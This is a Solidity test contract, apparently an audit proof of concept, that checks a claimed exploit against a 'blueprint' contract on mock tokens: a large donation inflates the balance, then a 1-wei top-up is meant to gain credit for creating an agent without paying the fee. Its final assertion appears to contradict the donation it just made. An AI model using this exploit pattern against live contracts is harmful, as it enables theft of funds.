// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L00_r2 is ExhibitHarness {
    address attacker = address(0xBEEF);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        // Give attacker enough to donate AND still pay the 100e18 fee if the claim is false
        mockToken.mint(attacker, 1_000_000e18 + 100e18 + 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        vm.startPrank(attacker);
        // Donate to inflate contract balance (keep 100e18+1 for the fee + topup)
        mockToken.transfer(address(blueprint), 1_000_000e18);
        // Top up with 1 wei to get a huge credit (per claim)
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        // Create agent using inflated credit
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();

        // Claim: attacker paid nothing (should still hold 1_000_000e18 + 100e18 + 1)
        assertEq(mockToken.balanceOf(attacker), 1_000_000e18 + 100e18 + 1, "attacker paid");
    }
}

